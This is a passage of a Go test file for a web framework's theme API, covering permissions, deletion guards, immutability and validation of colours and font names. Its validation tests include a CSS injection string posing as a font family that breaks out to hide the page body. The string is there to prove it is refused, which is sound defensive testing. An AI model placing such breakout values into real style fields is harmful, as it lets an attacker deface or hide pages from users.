			{"", "POST", "/ui_themes", body, 401},
			{"nobody", "POST", "/ui_themes", body, 401},
			{"plain", "POST", "/ui_appearances", map[string]any{"theme_id": id}, 403},
			{"service", "POST", "/ui_appearances", map[string]any{"theme_id": id}, 403},
			{"plain", "GET", "/ui_themes", nil, 200},
			{"plain", "GET", "/ui_appearances", nil, 200},
			{"", "GET", "/ui_themes", nil, 401},
			{"plain", "DELETE", "/ui_themes/" + id, nil, 403},
			{"service", "DELETE", "/ui_themes/" + id, nil, 403},
		} {
			if got, b, _ := e.call(c.method, c.path, c.tok, c.body, ""); got != c.want {
				t.Errorf("%s %s as %q: %d %s, want %d", c.method, c.path, c.tok, got, b, c.want)
			}
		}
		if n := e.count("/ui_themes"); n != 1 {
			t.Errorf("%d themes, want the one made by the person", n)
		}
	})
}

// An agent deletes a theme as a person does, under the same guard: the theme in force stays (409), and the kind is recorded in the outbox row.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestAnAgentDeletesAThemeButNotTheOneInForce(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		inForce, other := e.mustSave("agent", "in force", map[string]any{}), e.mustSave("agent", "other", map[string]any{})
		if code, body, _ := e.call("POST", "/ui_appearances", "agent", map[string]any{"theme_id": inForce}, ""); code != 201 {
			t.Fatalf("point: %d %s", code, body)
		}
		if c, b, _ := e.call("DELETE", "/ui_themes/"+inForce, "agent", nil, ""); c != 409 || !strings.Contains(b, "referenced") {
			t.Errorf("the agent deletes the theme in force: %d %s", c, b)
		}
		if c, b, _ := e.call("DELETE", "/ui_themes/"+other, "agent", nil, ""); c != 204 {
			t.Errorf("the agent deletes the other theme: %d %s", c, b)
		}
		for _, tok := range []string{"plain", "service"} {
			if c, b, _ := e.call("DELETE", "/ui_themes/"+inForce, tok, nil, ""); c != 403 {
				t.Errorf("%s deletes: %d %s", tok, c, b)
			}
		}
		var ev z0.Event
		for end := time.Now().Add(pgtest.Patience); time.Now().Before(end); time.Sleep(50 * time.Millisecond) {
			if got, ok := e.heard.find("ui_theme", "delete"); ok {
				ev = got
				break
			}
		}
		if ev.RecordID != other || strings.Join(ev.Tags, ",") != "kind:agent,via:key-1" {
			t.Errorf("the delete event %+v tags %v", ev, ev.Tags)
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestAThemeNeverChanges(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		id := e.mustSave("person", "a", map[string]any{})
		_, _, h := e.call("GET", "/ui_themes/"+id, "person", nil, "")
		for _, method := range []string{"PUT", "PATCH"} {
			c, b, _ := e.call(method, "/ui_themes/"+id, "person", map[string]any{"name": "b", "tokens": map[string]any{}}, h.Get("ETag"))
			if c != 405 {
				t.Errorf("%s: %d %s", method, c, b)
			}
		}
		if c, _, _ := e.call("POST", "/ui_themes/"+id+"/restore", "person", nil, ""); c != 404 && c != 405 {
			t.Errorf("restore: %d", c)
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestTheOpenAPIAndTheCatalogueCarryTheTwoResources(t *testing.T) {
	e := newEnv(t, "memory")
	_, doc, _ := e.call("GET", "/openapi.json", "person", nil, "")
	for _, want := range []string{"/ui_themes", "/ui_appearances", "warnings", "set_kind", "created_kind"} {
		if !strings.Contains(doc, want) {
			t.Errorf("openapi.json lacks %s", want)
		}
	}
}

// The base theme the application writes in code is checked when the theme type is made, by the grammar and the floor a stored theme meets,
// and so is each family the application hosts.
func TestABadBaseThemeIsAnErrorWhenTheThemeIsMade(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		base  theme.Theme
		fonts []string
	}{
		"an injection in a colour":      {base: theme.Theme{Light: theme.Tokens{"primary": injections[0]}}},
		"a font that is not hosted":     {base: theme.Theme{Shared: theme.Tokens{"font-sans": "Evil, sans-serif"}}},
		"text the colour of the ground": {base: theme.Theme{Light: theme.Tokens{"foreground": "#ffffff", "background": "#ffffff"}}},
		"a translucent ground":          {base: theme.Theme{Dark: theme.Tokens{"card": "#ffffff00"}}},
		"a family that breaks out":      {fonts: []string{`Evil";}body{display:none`}},
		"a family with a quote":         {fonts: []string{`Evil"`}},
		"a family that is empty":        {fonts: []string{""}},
		"a family with two spaces":      {fonts: []string{"Plus  Jakarta"}},
		"a family of 41 characters":     {fonts: []string{strings.Repeat("a", 41)}},
		"a family that starts with -":   {fonts: []string{"-Evil"}},
		"a good family beside a bad":    {fonts: []string{"Outfit", "Bad;"}},
	} {
		if got, err := ui.NewTheme(c.base, c.fonts...); err == nil || len(got.Fonts) != 0 || len(got.Base.Light)+len(got.Base.Dark)+len(got.Base.Shared) != 0 {
			t.Errorf("%s: %+v %v", name, got, err)
		}
	}
	th, err := ui.NewTheme(theme.Theme{Light: theme.Tokens{"border": "F7F6F2"}, Shared: theme.Tokens{"font-sans": "Evil, 1abc, sans-serif"}}, "Evil", "1abc", "Plus Jakarta Sans")
	if err != nil {
		t.Fatalf("a font the application hosts: %v", err)
	}
	// the value the app lists holds the base in its normal form (a digit at the start of a family is quoted)
	if th.Base.Light["border"] != "#f7f6f2" || th.Base.Shared["font-sans"] != `Evil, "1abc", sans-serif` || len(th.Fonts) != 3 {
		t.Errorf("the checked theme: %+v", th)
	}
	if _, err := ui.NewTheme(theme.Theme{}); err != nil {
		t.Errorf("no base: %v", err)
	}
}

// A theme type that did not go through NewTheme is still judged: while its Base is unfit no theme is saved, and the refusal names the base.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestAnUnfitBaseRefusesEveryWrite(t *testing.T) {
	for name, th := range map[string]ui.UITheme{
		"an injection in a colour": {Base: theme.Theme{Light: theme.Tokens{"primary": injections[0]}}},
		"a bad font name":          {Fonts: []string{"Evil;"}},
		"text under the floor":     {Base: theme.Theme{Light: theme.Tokens{"foreground": "#ffffff", "background": "#ffffff"}}},
	} {
		for _, store := range stores {
			t.Run(name+"/"+store, func(t *testing.T) {
				e := newEnvWith(t, store, th)
				for _, tok := range []string{"person", "agent"} {
					code, body, _ := e.save(tok, "fine", map[string]any{})
					if code < 400 || !strings.Contains(body, "the base theme") {
						t.Errorf("as %s: %d %s", tok, code, body)
					}
				}
				if n := e.count("/ui_themes"); n != 0 {
					t.Errorf("%d themes are stored", n)
				}
			})
		}
	}
}

// The floor is read on the merge over the application's own tokens: a Base with a near black ground and light text, and a stored theme whose
// text is the colour of that ground. Over the default alone (a white ground) that text is readable, so only the merge refuses it.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestTheFloorIsReadOverTheBaseTheTypeCarries(t *testing.T) {
	const ink, paper = "#101010", "#f5f5f5"
	base, err := ui.NewTheme(theme.Theme{Light: theme.Tokens{
		"background": ink, "foreground": paper, "card": ink, "card-foreground": paper, "popover": ink, "popover-foreground": paper,
		"primary": paper, "primary-foreground": ink, "ring": paper, "destructive": "#d00000",
	}})
	if err != nil {
		t.Fatal(err)
	}
	for _, store := range stores {
		t.Run(store, func(t *testing.T) {
			e := newEnvWith(t, store, base)
			if code, body, _ := e.save("person", "same as the base", map[string]any{}); code != 201 {
				t.Errorf("a theme that changes nothing: %d %s", code, body)
			}
			code, body, _ := e.save("person", "ink on ink", map[string]any{"light": map[string]any{"foreground": ink}})
			if code != 422 || !strings.Contains(body, "light mode: foreground on background is 1.00:1") {
				t.Errorf("text the colour of the base's ground: %d %s", code, body)
			}
		})
	}
}

// WithThemes adds both resources, with their tables, without a schema of the application.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestTheThemesComeWithTheirTables(t *testing.T) {
	for _, enabled := range []bool{false, true} {
		newPG(t, "testdata/menu_schema.sql")
		opts := []ui.Option{ui.WithSession(z0.Session{Cookie: "__Host-z0_session", Verify: verify, Login: "/login"})}
		if enabled {
			opts = append(opts, ui.WithThemes())
		}
		u, err := ui.New([]z0.Interface{OrderRow{}}, opts...)
		if err != nil {
			t.Fatal(err)
		}
		app, err := z0.New([]z0.Interface{OrderRow{}}, u.Plugin(), z0.WithAuth(aud, verify, "https://idp.test"), withPublic(http.NotFoundHandler(), "/login"))
		if err != nil {
			t.Fatal(err)
		}
		for _, path := range []string{"/ui_themes", "/ui_appearances"} {
			r := httptest.NewRequest("GET", path, nil)
			r.Host = "localhost"
			r.Header.Set("Authorization", "Bearer person")
			w := httptest.NewRecorder()
			app.ServeHTTP(w, r)
			want := 404
			if enabled {
				want = 200
			}
			if w.Code != want {
				t.Errorf("WithThemes %t: %s: %d want %d: %s", enabled, path, w.Code, want, w.Body)
			}
		}
		app.Close()
	}
}
